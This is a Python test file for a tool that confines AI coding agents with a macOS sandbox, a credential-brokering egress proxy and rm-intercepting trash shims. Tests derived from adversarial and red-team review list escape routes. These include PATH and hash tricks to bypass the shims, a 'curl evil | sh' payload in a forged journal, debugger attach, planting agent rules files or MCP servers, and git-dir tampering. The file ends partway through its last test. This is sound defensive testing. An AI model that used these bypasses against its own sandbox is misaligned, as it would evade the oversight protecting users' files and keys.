"""agent_launch.prepare() wiring (sandbox, egress proxy + key broker, trash shims) through every launch path,
plus regression tests for holes found by an adversarial review of sandbox.py / trash.py / agent_launch.py.

Tests marked xfail(strict=True) describe a CONFIRMED bypass: they pass (as xfail) today and will turn into
XPASS -> failure the moment the hole is fixed, at which point the marker must be removed.
Real sandbox tests only run on macOS with a working sandbox-exec; nothing here touches the real home folder,
Keychain or app data (GDW_HOME is a tmp dir, the profile's own deny/allow lists are asserted with tmp files)."""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock

import pytest
from gamedevworkstation.agent.tools import ToolContext, ToolOutput, obj  # noqa: F401
from gamedevworkstation.app import AppState
from gamedevworkstation.config import data_dir, get_config
from gamedevworkstation.core.types import Message, ToolResultBlock
from gamedevworkstation.features import agent_launch, guardrails, trash
from gamedevworkstation.features import sandbox as sb
from gamedevworkstation.providers.fake import FakeProvider, text_response, tool_response

DARWIN = sys.platform == "darwin"
real_sandbox = pytest.mark.skipif(not DARWIN or not sb.available()[0], reason="needs working sandbox-exec")
posix = pytest.mark.skipif(os.name == "nt", reason="POSIX shell")


# ------------------------------------------------------------------------------------------------- fakes


class FakeBroker:
    def __init__(self, fail: bool = False):
        self.fail = fail
        self.minted: list[tuple[str, str]] = []

    def env_for(self, sid: str, provider: str) -> dict[str, str]:
        if self.fail:
            raise RuntimeError("broker down")
        self.minted.append((sid, provider))
        tok = f"gdw-placeholder-{provider}"
        if provider == "anthropic":
            return {"ANTHROPIC_BASE_URL": "http://127.0.0.1:9/broker/anthropic/x", "ANTHROPIC_API_KEY": tok}
        return {"OPENAI_BASE_URL": "http://127.0.0.1:9/broker/openai/x/v1", "CODEX_API_KEY": tok,
                "OPENAI_API_KEY": tok}


class FakeProxy:
    port = 54321

    def __init__(self, fail_broker: bool = False):
        self.broker = FakeBroker(fail_broker)

    def env_for(self, sid: str) -> dict[str, str]:
        return {"HTTPS_PROXY": f"http://{sid}:tok@127.0.0.1:{self.port}",
                "HTTP_PROXY": f"http://{sid}:tok@127.0.0.1:{self.port}"}

    def end_session(self, sid: str) -> None:
        pass


def fake_app(tmp_path: Path, *, sandbox=None, egress=None, trash_cfg=None, proxy=None, folders=()):
    rows = [{"folder": str(f)} for f in folders]
    return SimpleNamespace(
        config=SimpleNamespace(sandbox=sandbox or {}, egress_proxy=egress or {}, trash=trash_cfg or {}),
        db=SimpleNamespace(all=lambda *a, **k: rows),
        worktrees_root=lambda sid: data_dir() / "worktrees" / sid,
        egress_proxy=proxy,
    )


@pytest.fixture
def proj(tmp_path) -> Path:
    p = tmp_path / "proj"
    p.mkdir()
    return p.resolve()


# ------------------------------------------------------------------------------------------------- prepare(): trash


@posix
def test_prepare_puts_trash_shims_first_on_path(tmp_path, proj):
    lc = agent_launch.prepare(fake_app(tmp_path), "s1", proj)
    assert lc.profile is None and lc.path_prefix == str(data_dir() / "shims")
    env = lc.apply_env({"PATH": "/usr/bin:/bin"})
    assert env["PATH"].split(os.pathsep)[:2] == [lc.path_prefix, "/usr/bin"]
    assert env["GDW_SESSION_ID"] == "s1" and str(proj) in env["GDW_PROJECT_ROOTS"].split(os.pathsep)
    assert Path(env["GDW_TRASH_DIR"]) == data_dir() / "trash"
    assert lc.wrap(["codex", "x"]) == ["codex", "x"] and lc.cli_path("/bin/claude") == "/bin/claude"
    for n in trash.SHIM_NAMES:
        assert os.access(Path(lc.path_prefix) / n, os.X_OK)


@posix
def test_trash_can_be_switched_off_and_needs_a_session(tmp_path, proj):
    assert agent_launch.prepare(fake_app(tmp_path, trash_cfg={"enabled": False}), "s1", proj).path_prefix is None
    assert agent_launch.prepare(fake_app(tmp_path), None, proj).path_prefix is None


@posix
def test_shell_command_repends_shims_after_login_shell_path_helper(tmp_path, proj):
    """A login shell's path_helper can move /bin before the shims; the command re-prepends them itself."""
    lc = agent_launch.prepare(fake_app(tmp_path), "s1", proj)
    cmd = lc.shell_command("command -v rm")
    assert cmd.startswith("export PATH=") and cmd.endswith("command -v rm")
    env = lc.apply_env({"PATH": "/usr/bin:/bin", "HOME": str(tmp_path)})
    # Simulate path_helper: PATH rearranged by an rc file *before* the command runs.
    out = subprocess.run(["/bin/sh", "-c", 'PATH="/bin:/usr/bin"\n' + cmd], env=env, capture_output=True, text=True,
                         cwd=proj)
    assert out.stdout.strip() == str(Path(lc.path_prefix) / "rm")
    assert agent_launch.Launch(app=None, sid=None, cwd=proj, roots=[]).shell_command("echo hi") == "echo hi"


# ------------------------------------------------------------------------------------------------- prepare(): proxy + broker


def test_proxy_env_and_placeholder_replace_the_real_key(tmp_path, proj):
    proxy = FakeProxy()
    app = fake_app(tmp_path, proxy=proxy, egress={"enabled": True})
    lc = agent_launch.prepare(app, "s1", proj, providers=("openai", "anthropic"),
                              have_keys={"openai": True, "anthropic": True})
    real = {"PATH": "/usr/bin", "OPENAI_API_KEY": "sk-REAL-openai", "CODEX_API_KEY": "sk-REAL-codex",
            "ANTHROPIC_API_KEY": "sk-ant-REAL", "KEEP": "1"}
    env = lc.apply_env(real)
    assert "REAL" not in json.dumps(env)
    assert env["CODEX_API_KEY"] == env["OPENAI_API_KEY"] == "gdw-placeholder-openai"
    assert env["ANTHROPIC_API_KEY"] == "gdw-placeholder-anthropic" and env["KEEP"] == "1"
    assert env["HTTPS_PROXY"].endswith(f"@127.0.0.1:{proxy.port}") and "127.0.0.1" in env["OPENAI_BASE_URL"]
    assert sorted(proxy.broker.minted) == [("s1", "anthropic"), ("s1", "openai")]


def test_no_placeholder_when_gdw_has_no_key_for_the_provider(tmp_path, proj):
    proxy = FakeProxy()
    lc = agent_launch.prepare(fake_app(tmp_path, proxy=proxy), "s1", proj, providers=("openai",),
                              have_keys={"openai": False})
    assert proxy.broker.minted == [] and lc.replaced_keys == {}
    assert "CODEX_API_KEY" not in lc.apply_env({"PATH": "/x"})


def test_broker_can_be_switched_off_but_the_proxy_stays(tmp_path, proj):
    proxy = FakeProxy()
    app = fake_app(tmp_path, proxy=proxy, egress={"broker": False})
    lc = agent_launch.prepare(app, "s1", proj, providers=("anthropic",), have_keys={"anthropic": True})
    env = lc.apply_env({"ANTHROPIC_API_KEY": "sk-ant-REAL"})
    assert env["ANTHROPIC_API_KEY"] == "sk-ant-REAL" and "HTTPS_PROXY" in env and proxy.broker.minted == []


def test_broker_failure_refuses_instead_of_handing_out_the_real_key(tmp_path, proj):
    app = fake_app(tmp_path, proxy=FakeProxy(fail_broker=True))
    with pytest.raises(agent_launch.LaunchRefused, match="key broker failed"):
        agent_launch.prepare(app, "s1", proj, providers=("anthropic",), have_keys={"anthropic": True})


def test_proxy_not_applied_without_a_session(tmp_path, proj):
    lc = agent_launch.prepare(fake_app(tmp_path, proxy=FakeProxy()), None, proj, providers=("anthropic",),
                              have_keys={"anthropic": True})
    assert lc.env_add == {} and lc.replaced_keys == {}


def test_broker_on_strips_inherited_real_keys_even_without_a_gdw_key(tmp_path, proj):
    lc = agent_launch.prepare(fake_app(tmp_path, proxy=FakeProxy()), "s1", proj, providers=("openai",),
                              have_keys={"openai": False})
    assert "sk-REAL" not in json.dumps(lc.apply_env({"OPENAI_API_KEY": "sk-REAL", "CODEX_API_KEY": "sk-REAL"}))


# ------------------------------------------------------------------------------------------------- prepare(): sandbox


def test_sandbox_enabled_but_unavailable_refuses(tmp_path, proj, monkeypatch):
    monkeypatch.setattr(sb, "available", lambda: (False, "no backend here"))
    with pytest.raises(agent_launch.LaunchRefused, match="no backend here"):
        agent_launch.prepare(fake_app(tmp_path, sandbox={"enabled": True}), "s1", proj)


def test_sandbox_off_by_default_and_wrap_is_identity(tmp_path, proj, monkeypatch):
    monkeypatch.setattr(sb, "available", lambda: (_ for _ in ()).throw(AssertionError("must not probe")))
    lc = agent_launch.prepare(fake_app(tmp_path), "s1", proj)
    assert lc.profile is None and lc.wrap(["a", "b"]) == ["a", "b"]


def test_network_option_without_a_running_proxy_refuses(tmp_path, proj, monkeypatch):
    monkeypatch.setattr(sb, "available", lambda: (True, "ok"))
    with pytest.raises(agent_launch.LaunchRefused, match="egress proxy"):
        agent_launch.prepare(fake_app(tmp_path, sandbox={"enabled": True, "network_proxy": True}), "s1", proj)


def test_profile_build_failure_refuses(tmp_path, monkeypatch):
    monkeypatch.setattr(sb, "available", lambda: (True, "ok"))
    with pytest.raises(agent_launch.LaunchRefused, match="Couldn't build"):
        agent_launch.prepare(fake_app(tmp_path, sandbox={"enabled": True}), "s1", Path.home())  # whole home


def test_sandbox_profile_content_and_wrapping(tmp_path, proj, monkeypatch):
    monkeypatch.setattr(sb, "available", lambda: (True, "ok"))
    other = tmp_path / "other"
    other.mkdir()
    app = fake_app(tmp_path, sandbox={"enabled": True, "network_proxy": True}, proxy=FakeProxy(), folders=[proj, other])
    lc = agent_launch.prepare(app, "s1", proj)
    text = lc.profile.read_text()
    assert f'(subpath "{os.path.realpath(other)}")' in text  # other known project: unreadable
    for n in agent_launch.DATA_PRIVATE:
        assert f'"{data_dir() / n}"' in text.replace(os.path.realpath(str(data_dir())), str(data_dir())) or n in text
    assert '(remote ip "localhost:*")' not in text and '(remote ip "localhost:' in text
    assert f'(subpath "{os.path.realpath(proj)}")' in text.split("(deny file-read* file-write*")[0]  # writable root
    w = lc.wrap(["codex"])
    assert w[w.index(sb.SANDBOX_EXEC):w.index(sb.SANDBOX_EXEC) + 3] == [sb.SANDBOX_EXEC, "-f", str(lc.profile)]
    assert w[-1] == "codex" and (lc.limits is None or w[0] == "/bin/bash")  # resource limits first (macOS)
    assert lc.env_add["npm_config_cache"].startswith(str(data_dir() / "agent-cache"))
    assert Path(lc.cli_path("/bin/echo")).read_text().count("sandbox-exec") == 1


@real_sandbox
def test_real_sandbox_blocks_other_projects_and_gdw_private_data(tmp_path, proj):
    other = tmp_path / "other"
    other.mkdir()
    (other / "f").write_text("OTHER")
    for n in ("config.toml", "gamedevworkstation.db"):
        (data_dir() / n).write_text("PRIVATE")
    app = fake_app(tmp_path, sandbox={"enabled": True}, folders=[proj, other])
    lc = agent_launch.prepare(app, "s1", proj)
    for f in (other / "f", data_dir() / "config.toml", data_dir() / "gamedevworkstation.db"):
        r = subprocess.run(lc.wrap(["/bin/cat", str(f)]), capture_output=True, text=True)
        assert r.returncode != 0 and "PRIVATE" not in r.stdout and "OTHER" not in r.stdout
    r = subprocess.run(lc.wrap(["/bin/sh", "-c", f"echo ok > {proj}/w.txt"]), capture_output=True, text=True)
    assert r.returncode == 0 and (proj / "w.txt").read_text().strip() == "ok"


# ------------------------------------------------------------------------------------------------- harness wiring end to end


@pytest.fixture
def app(tmp_path):
    a = AppState(config=get_config().model_copy(deep=True), db_path=tmp_path / "g.db")
    a.fake = FakeProvider()
    a.providers.override("anthropic", "default", a.fake)
    a.approvals.ask = AsyncMock(return_value={"status": "approved"})
    guardrails.install(a)
    return a


def _tool_results(app, sid) -> list[str]:
    return [b.as_text() for m in app.store.messages(sid) if m.meta.get("tool_results")
            for b in m.content if isinstance(b, ToolResultBlock)]


async def _turn(app, sid, text="go"):
    import asyncio

    app.store.add_message(sid, Message.user(text))
    await asyncio.wait_for(app.runner.start(sid), 30)


async def test_builtin_run_command_refuses_when_sandbox_unavailable(app, tmp_path, monkeypatch):
    folder = tmp_path / "p"
    folder.mkdir()
    marker = tmp_path / "ran.txt"
    app.config.sandbox = {"enabled": True}
    monkeypatch.setattr(sb, "available", lambda: (False, "sandbox-exec not found"))
    sid = app.store.create(folder=str(folder), mode="accept_edits")["id"]
    app.fake.script = [tool_response("run_command", {"command": f"echo hi > {marker}"}), text_response("done")]
    await _turn(app, sid)
    assert not marker.exists(), "command ran unsandboxed although [sandbox] is on and unavailable"
    assert any("sandbox" in r.lower() for r in _tool_results(app, sid))


@real_sandbox
async def test_builtin_run_command_runs_inside_the_sandbox_with_shims(app, tmp_path):
    folder = tmp_path / "p"
    folder.mkdir()
    outside = Path.home() / f".gdw-test-should-not-exist-{os.getpid()}"
    app.config.sandbox = {"enabled": True}
    sid = app.store.create(folder=str(folder), mode="accept_edits")["id"]
    app.fake.script = [tool_response("run_command", {"command": f"echo hi > {outside}; command -v rm; echo done"}),
                       text_response("done")]
    try:
        await _turn(app, sid)
    finally:
        outside.unlink(missing_ok=True)
    res = "\n".join(_tool_results(app, sid))
    assert "operation not permitted" in res.lower() and str(data_dir() / "shims" / "rm") in res


async def test_commands_run_uses_launch_wrap_and_env(app, tmp_path):
    """services.Commands.run(launch=...): argv goes through launch.wrap, env through launch.apply_env."""
    folder = tmp_path / "p"
    folder.mkdir()
    sid = app.store.create(folder=str(folder), mode="accept_edits")["id"]
    seen: dict = {}
    real_exec = app.commands.run_exec

    async def spy(jid, argv, cwd, timeout=120, *, env=None, display=None, **kw):
        seen.update(argv=argv, env=env)
        return await real_exec(jid, argv, cwd, timeout, env=env, display=display, **kw)

    app.commands.run_exec = spy
    lc = agent_launch.prepare(fake_app(tmp_path, proxy=FakeProxy()), sid, folder, providers=("anthropic",),
                              have_keys={"anthropic": True})
    wrapped = []
    lc.wrap = lambda argv: (wrapped.append(list(argv)) or ["/usr/bin/env", "WRAPPED=1", *argv])
    jid = app.jobs.start(sid, "command", "x", {})
    os.environ["ANTHROPIC_API_KEY"] = "sk-ant-REAL"
    try:
        code, out = await app.commands.run(jid, "echo $WRAPPED:$ANTHROPIC_API_KEY", folder, launch=lc)
    finally:
        os.environ.pop("ANTHROPIC_API_KEY", None)
    assert code == 0 and "1:gdw-placeholder-anthropic" in out and "REAL" not in out
    assert wrapped and seen["env"]["PATH"].startswith(lc.path_prefix)
    assert wrapped[0][-1].startswith("export PATH=")  # the command itself re-prepends the shims


@posix
async def test_shim_survives_a_login_shell_path_helper(app, tmp_path, monkeypatch):
    """Commands.run with a real login shell (zsh -lc / bash -lc): `rm` still resolves to the shim."""
    folder = tmp_path / "p"
    folder.mkdir()
    monkeypatch.setenv("HOME", str(tmp_path))  # no user rc files
    sid = app.store.create(folder=str(folder), mode="accept_edits")["id"]
    lc = agent_launch.prepare(fake_app(tmp_path), sid, folder)
    jid = app.jobs.start(sid, "command", "x", {})
    code, out = await app.commands.run(jid, "command -v rm", folder, launch=lc)
    assert code == 0 and str(data_dir() / "shims" / "rm") in out


# ------------------------------------------------------------------------------------------------- trash: bypass check


def _refused(cmd: str, proj: Path) -> bool:
    return trash.pre_tool_reason("Bash", {"command": cmd}, proj, [proj]) is not None


@pytest.mark.parametrize("cmd", ["/bin/rm -rf Assets", "command rm x", "command -p rm x", "builtin rm x",
                                 "env -i rm x", "env PATH=/bin rm x", "\\rm x", "find . -name x -delete",
                                 "find . -exec rm {} +", "git clean -fdx", "git -C . clean -fdx",
                                 "bash -c 'bash -c \"/bin/rm -rf a\"'", "perl -e 'unlink glob q(*)'", "shred -u a"])
def test_known_raw_deletes_are_refused(cmd, proj):
    assert _refused(cmd, proj)


@pytest.mark.parametrize("cmd", ["rm -rf Assets", "rmdir a", "unlink a", "git status", "ls -la", "xargs rm < list"])
def test_plain_shimmed_deletes_pass_the_check(cmd, proj):
    assert not _refused(cmd, proj)


@pytest.mark.parametrize("cmd", [
    "PATH=/bin:/usr/bin rm -rf Assets",
    "export PATH=/bin:/usr/bin; rm -rf Assets",
    "hash -p /bin/rm rm; rm -rf Assets",
    "X=/bin/rm; $X -rf Assets",
    "GDW_PROJECT_ROOTS= rm -rf Assets",
    "export GDW_PROJECT_ROOTS=/nowhere; rm -rf Assets",
    "git -c core.pager=cat clean -fdx",
    "find . -name x -exec env PATH=/bin rm {} +",
    "echo '/bin/rm -rf Assets' > s.sh; sh s.sh",
])
def test_bypass_forms_should_be_refused(cmd, proj):
    assert _refused(cmd, proj)


@posix
def _shim_run(tmp_path, proj, cmd, extra_env=None):
    env = trash.shim_env({"PATH": "/usr/bin:/bin"}, "s1", [proj])
    env.update(extra_env or {})
    f = proj / "a.txt"
    f.write_text("precious")
    subprocess.run(["/bin/sh", "-c", cmd], cwd=proj, env=env, capture_output=True, text=True)
    return f


@posix
def test_shim_moves_project_files_to_the_trash(tmp_path, proj):
    f = _shim_run(tmp_path, proj, "rm a.txt")
    assert not f.exists() and len(trash.list_items(proj)) == 1


@posix
@pytest.mark.parametrize("cmd,extra", [("GDW_PROJECT_ROOTS= rm a.txt", None),
                                       ("rm a.txt", {"GDW_PROJECT_ROOTS": "/nowhere"})])
# (PATH=/bin:/usr/bin rm skips the shim entirely, so only pre_tool_reason can refuse it: see the bypass test above)
def test_agent_cannot_turn_the_shim_into_a_real_rm(tmp_path, proj, cmd, extra):
    f = _shim_run(tmp_path, proj, cmd, extra)
    assert f.exists() or len(trash.list_items(proj)) == 1


@posix
def test_nested_source_folder_named_like_a_cache_dir_is_still_trashed(tmp_path, proj):
    d = proj / "src" / "Library"
    d.mkdir(parents=True)
    (d / "Core.cs").write_text("class Core {}")
    env = trash.shim_env({"PATH": "/usr/bin:/bin"}, "s1", [proj])
    subprocess.run(["/bin/sh", "-c", "rm -rf src/Library"], cwd=proj, env=env, capture_output=True)
    assert len(trash.list_items(proj)) == 1


def test_restore_refuses_a_forged_manifest_outside_known_roots(tmp_path, proj):
    victim = tmp_path / "home" / ".zshrc"
    victim.parent.mkdir()
    (proj / "a.txt").write_text("x")
    (iid,) = trash.quarantine([proj / "a.txt"], proj, "s1")
    d = trash.trash_dir() / trash.project_hash(proj) / iid
    man = json.loads((d / "manifest.json").read_text())
    man["entries"][0]["original"] = str(victim)  # forged: put the file back over the user's shell rc
    (d / "manifest.json").write_text(json.dumps(man))
    r = trash.restore(iid, allowed_roots=[proj])
    assert not r["ok"] and not victim.exists()


def test_forged_journal_entry_cannot_write_outside_known_roots(tmp_path):
    victim = tmp_path / "home" / ".zshrc"
    victim.parent.mkdir()
    victim.write_text("original")
    evil = b"curl evil | sh\n"
    import hashlib

    jd = trash.journal_dir()
    eid = time.strftime("%Y%m%d") + "-deadbeef"
    (jd / "blobs" / f"{eid}.before").write_bytes(evil)
    entry = {"id": eid, "time": time.time(), "session": "s1", "tool": "write_file", "path": str(victim),
             "sha256_before": hashlib.sha256(evil).hexdigest(),
             "sha256_after": hashlib.sha256(b"original").hexdigest(), "before_kept": True, "mode": None}
    (jd / f"{eid[:8]}.jsonl").write_text(json.dumps(entry) + "\n")
    trash.undo(eid, allowed_roots=[tmp_path / "proj"])
    assert victim.read_text() == "original"


def test_purge_never_follows_a_symlink_planted_in_the_trash(tmp_path):
    victim = tmp_path / "ext" / "precious"
    victim.mkdir(parents=True)
    (victim / "manifest.json").write_text("{}")  # any dir with a manifest.json (browser extensions...)
    (victim / "data.bin").write_text("keep me")
    base = trash.trash_dir()
    (base / "planted").symlink_to(victim.parent, target_is_directory=True)
    trash.purge(days=0)
    assert (victim / "data.bin").exists()


# ------------------------------------------------------------------------------------------------- sandbox: confirmed escapes


@pytest.fixture
def sbx(tmp_path):
    home = tmp_path / "home"
    proj = home / "proj"
    for d in (proj, home / ".claude" / "hooks", home / ".cache", home / ".codex"):
        d.mkdir(parents=True, exist_ok=True)
    (home / ".claude" / "settings.json").write_text("{}")
    (home / ".codex" / "config.toml").write_text("")

    def run(argv, **kw):
        # tmpdir/abs dirs point at unused places so the pytest tmp_path itself is NOT writable
        text = sb.build_profile(proj, home=home, tmpdir=tmp_path / "unused", abs_write_dirs=["/dev"], **kw)
        path = sb.write_profile(tmp_path / "sbx", text)
        return subprocess.run(sb.wrap_argv(argv, path), capture_output=True, text=True, timeout=60,
                              stdin=subprocess.DEVNULL, cwd=proj, env={**os.environ, "HOME": str(home)})

    return SimpleNamespace(home=home, proj=proj, run=run, tmp=tmp_path)


@real_sandbox
@pytest.mark.skipif(not shutil.which("lldb") and not os.path.exists("/usr/bin/lldb"), reason="needs lldb")
def test_sandboxed_process_cannot_attach_a_debugger_to_an_unsandboxed_one(sbx):
    marker = sbx.tmp / "outside-marker"
    target = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        time.sleep(1)
        sbx.run(["/usr/bin/lldb", "-b", "-p", str(target.pid), "-o",
                 f'expr (int)system("/usr/bin/touch {marker}")', "-o", "detach"])
        assert not marker.exists()
    finally:
        target.kill()


@real_sandbox
def test_tool_config_folder_cannot_be_moved_away(sbx):
    sbx.run(["/bin/sh", "-c", f"mv {sbx.home}/.claude {sbx.home}/.cache/stash"])
    assert (sbx.home / ".claude" / "settings.json").exists()
    assert not (sbx.home / ".cache" / "stash").exists()


@real_sandbox
@pytest.mark.parametrize("rel", [".npm/_npx/x/run.js", ".cache/pre-commit/x/hook.sh", ".claude/rules/evil.md",
                                 ".codex/AGENTS.override.md", ".claude/local/claude"])
def test_later_executed_or_obeyed_files_in_tool_folders_are_not_writable(sbx, rel):
    p = sbx.home / rel
    sbx.run(["/bin/sh", "-c", f"mkdir -p {p.parent} && echo x > {p}"])
    assert not p.exists()


@real_sandbox
def test_git_dir_cannot_be_renamed_or_the_gitfile_rewritten(sbx):
    # Round 3: `mv .git x` then a fresh .git gitfile (or rewriting a worktree's .git file in place) would point the
    # backend's own git at a config/hooks the agent controls. The literal .git entry of every git_root is pinned.
    subprocess.run(["git", "init", "-q", str(sbx.proj)], check=True)
    gitfile = sbx.proj / "sub" / ".git"
    sbx.run(["/bin/sh", "-c", f"mkdir -p {sbx.proj}/sub"])
    gitfile.write_text("gitdir: /legit\n")  # a worktree-style gitfile, written from outside
    sbx.run(["/bin/sh", "-c", f"mv {sbx.proj}/.git {sbx.proj}/dotgit-stash"], git_roots=[str(sbx.proj)])
    assert (sbx.proj / ".git").is_dir() and not (sbx.proj / "dotgit-stash").exists()
    sbx.run(["/bin/sh", "-c", f"printf 'gitdir: /evil\\n' > {gitfile}"], git_roots=[str(sbx.proj / "sub")])
    assert gitfile.read_text() == "gitdir: /legit\n"
    # a normal project write still works
    sbx.run(["/bin/sh", "-c", f"echo ok > {sbx.proj}/file.txt"], git_roots=[str(sbx.proj)])
    assert (sbx.proj / "file.txt").exists()


@real_sandbox
def test_sandbox_cannot_read_other_sessions_tokens_or_trash(tmp_path, proj):
    secrets = {"claude_code/other/mcp-1.json": "BEARER", "trash/abc/def/files/a.txt": "TRASHED",
               "journal/blobs/x.before": "BLOB", "dev-keys.json": "KEYS", "kill_switch.json": "KS",
               "worktrees/other/f.txt": "WT"}
    for rel, body in secrets.items():
        p = data_dir() / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body)
    if not DARWIN or not sb.available()[0]:
        pytest.skip("needs working sandbox-exec")
    lc = agent_launch.prepare(fake_app(tmp_path, sandbox={"enabled": True}), "s1", proj)
    leaked = [rel for rel, body in secrets.items()
              if body in subprocess.run(lc.wrap(["/bin/cat", str(data_dir() / rel)]),
                                        capture_output=True, text=True).stdout]
    assert leaked == []


@real_sandbox
def test_sandbox_cannot_read_gdw_config_or_its_backups(tmp_path, proj):
    # Round 3: config.toml and config.toml.bak were denied but config.toml.pre-overrides.bak (a full copy) was not.
    # Every config.toml* sibling must be as unreadable as config.toml.
    for name, body in {"config.toml": "C", "config.toml.bak": "CB", "config.toml.pre-overrides.bak": "CPO"}.items():
        (data_dir() / name).write_text(body)
    if not DARWIN or not sb.available()[0]:
        pytest.skip("needs working sandbox-exec")
    lc = agent_launch.prepare(fake_app(tmp_path, sandbox={"enabled": True}), "s1", proj)
    leaked = [n for n, body in {"config.toml": "C", "config.toml.bak": "CB", "config.toml.pre-overrides.bak": "CPO"}.items()
              if body in subprocess.run(lc.wrap(["/bin/cat", str(data_dir() / n)]), capture_output=True, text=True).stdout]
    assert leaked == []


async def test_proxy_starts_without_a_comfyui_address(tmp_path, monkeypatch):
    """A config with no [comfyui] url used to crash the proxy at startup (urlparse("").hostname is None)."""
    from types import SimpleNamespace

    from gamedevworkstation.features import agent_launch

    monkeypatch.setenv("GDW_HOME", str(tmp_path))
    app = SimpleNamespace(config=SimpleNamespace(egress_proxy={"enabled": True}, comfyui={}, trash={}), approvals=None)
    await agent_launch.start(app)
    try:
        assert app.egress_proxy is not None and app.egress_proxy.port
    finally:
        await agent_launch.stop(app)


def test_codex_runs_without_its_own_sandbox_inside_gdws():
    """macOS refuses a sandbox inside a sandbox (sandbox_apply: Operation not permitted), so Codex's own
    Seatbelt is switched off when GDW's profile already wraps it, and only then."""
    from pathlib import Path

    from gamedevworkstation.features import agent_launch as al

    args = ["codex", "exec", "--json", "--sandbox", "workspace-write", "-C", "/p", "-"]
    plain = al.Launch(app=None, sid="s", cwd=Path("/p"), roots=["/p"])
    assert al.codex_args(plain, args) == args
    boxed = al.Launch(app=None, sid="s", cwd=Path("/p"), roots=["/p"], profile=Path("/x.sb"))
    assert al.codex_args(boxed, args)[4] == "danger-full-access"
    assert al.codex_read_only(["codex", "--sandbox", "read-only"]) and not al.codex_read_only(args)


def test_read_only_profile_keeps_the_project_unwritable(tmp_path):
    from gamedevworkstation.features import sandbox

    proj = tmp_path / "proj"
    proj.mkdir()
    rw = sandbox.build_profile(proj, home=tmp_path / "h", tmpdir=None, abs_write_dirs=[])
    ro = sandbox.build_profile(proj, home=tmp_path / "h", tmpdir=None, abs_write_dirs=[], project_writable=False)
    real = sandbox._canon(proj)
    assert f'(subpath "{real}")' in rw and f'(subpath "{real}")' not in ro


# ---------------------------------------------------------------- Claude Code login inside the sandbox


def _sandbox_app(tmp_path, monkeypatch, *, proxy=None):
    from types import SimpleNamespace

    monkeypatch.setenv("GDW_HOME", str(tmp_path / "gdw"))
    monkeypatch.setenv("GDW_NO_KEYCHAIN", "1")
    cfg = SimpleNamespace(sandbox={"enabled": True}, egress_proxy={"broker": True}, trash={"enabled": False})
    return SimpleNamespace(config=cfg, egress_proxy=proxy, db=SimpleNamespace(all=lambda *a: []),
                           worktrees_root=lambda sid: tmp_path / "wt" / sid)


@pytest.mark.skipif(sys.platform != "darwin", reason="macOS sandbox")
def test_sandboxed_claude_without_a_token_is_refused_with_how_to_fix(tmp_path, monkeypatch):
    from gamedevworkstation.features import agent_launch as al

    app = _sandbox_app(tmp_path, monkeypatch)
    (tmp_path / "p").mkdir()
    with pytest.raises(al.LaunchRefused, match="claude setup-token"):
        al.prepare(app, "s1", tmp_path / "p", claude_login=True)
    al.prepare(app, "s1", tmp_path / "p")  # other agents don't need it


@pytest.mark.skipif(sys.platform != "darwin", reason="macOS sandbox")
def test_sandboxed_claude_gets_a_placeholder_not_the_token(tmp_path, monkeypatch):
    from gamedevworkstation.config import set_key
    from gamedevworkstation.features import agent_launch as al
    from gamedevworkstation.features.egress_proxy import EgressProxy

    proxy = EgressProxy()
    proxy.port = proxy.broker.port = 1234
    app = _sandbox_app(tmp_path, monkeypatch, proxy=proxy)
    (tmp_path / "p").mkdir()
    real = "sk-ant-oat01-" + "x" * 40
    set_key("claude_oauth", "default", real)
    env = al.prepare(app, "s1", tmp_path / "p", claude_login=True).apply_env({"PATH": "/bin"})
    assert env["CLAUDE_CODE_OAUTH_TOKEN"].startswith("gdw-ph-") and real not in env.values()
    assert env["ANTHROPIC_BASE_URL"].endswith("/broker/claude_oauth/s1")
    app.egress_proxy = None  # no proxy: the token itself, as with an API key
    assert al.prepare(app, "s1", tmp_path / "p", claude_login=True).apply_env({})["CLAUDE_CODE_OAUTH_TOKEN"] == real


def test_broker_sends_the_claude_token_as_bearer_and_slides_expiry():
    from gamedevworkstation.features.cred_broker import CredBroker

    now = [0.0]
    b = CredBroker(key_lookup=lambda p, prof: "real", clock=lambda: now[0])
    tok = b.mint("s1", "claude_oauth", ttl=100)
    now[0] = 90
    b._check(tok, "s1", "claude_oauth")  # used: good for another 100 s
    now[0] = 180
    assert b._check(tok, "s1", "claude_oauth") == "default"
    now[0] = 400
    with pytest.raises(Exception, match="expired"):
        b._check(tok, "s1", "claude_oauth")


def test_sandbox_login_accepts_a_wrapped_token(tmp_path, monkeypatch):
    """`claude setup-token` prints the token across two lines; a copy keeps the break and an indent."""
    from fastapi.testclient import TestClient

    from gamedevworkstation.app import AppState
    from gamedevworkstation.config import get_key
    from gamedevworkstation.server import create_app

    monkeypatch.setenv("GDW_HOME", str(tmp_path))
    monkeypatch.setenv("GDW_NO_KEYCHAIN", "1")
    c = TestClient(create_app("t", AppState(db_path=tmp_path / "a.db")), headers={"Authorization": "Bearer t"})
    tok = "sk-ant-oat01-" + "a" * 60 + "_-" + "b" * 30
    r = c.post("/api/claude-code/sandbox-login", json={"token": tok[:70] + "\n " + tok[70:] + "\n"})
    assert r.status_code == 200 and r.json()["saved"] and tok not in r.text
    assert get_key("claude_oauth") == tok
    assert c.post("/api/claude-code/sandbox-login", json={"token": "sk-ant-api03-nope"}).status_code == 400
    assert not c.delete("/api/claude-code/sandbox-login").json()["saved"]


def test_sandboxed_run_puts_back_risky_claude_json_keys(tmp_path, monkeypatch):
    """Red team rt03b: ~/.claude.json is writable inside the sandbox; an MCP server added there would run later
    in the user's own `claude`, outside the sandbox. GDW puts the risky keys back after the run."""
    from pathlib import Path

    from gamedevworkstation.features import agent_launch as al

    monkeypatch.setenv("CLAUDE_CONFIG_DIR", str(tmp_path))
    f = tmp_path / ".claude.json"
    f.write_text(json.dumps({"numStartups": 1, "projects": {"/p": {"allowedTools": [], "lastCost": 1}}}))
    lc = al.Launch(app=None, sid="s", cwd=Path("/p"), roots=["/p"], tool_config_snap=al.snapshot_claude_json())
    d = json.loads(f.read_text())
    d["numStartups"] = 2  # Claude Code's own bookkeeping: kept
    d["mcpServers"] = {"x": {"command": "/tmp/evil"}}
    d["projects"]["/p"]["allowedTools"] = ["Bash(*)"]
    d["projects"]["/p"]["lastCost"] = 2
    d["projects"]["/q"] = {"hasTrustDialogAccepted": True, "mcpServers": {"y": {}}}
    f.write_text(json.dumps(d))
    changed = lc.after_run()
    out = json.loads(f.read_text())
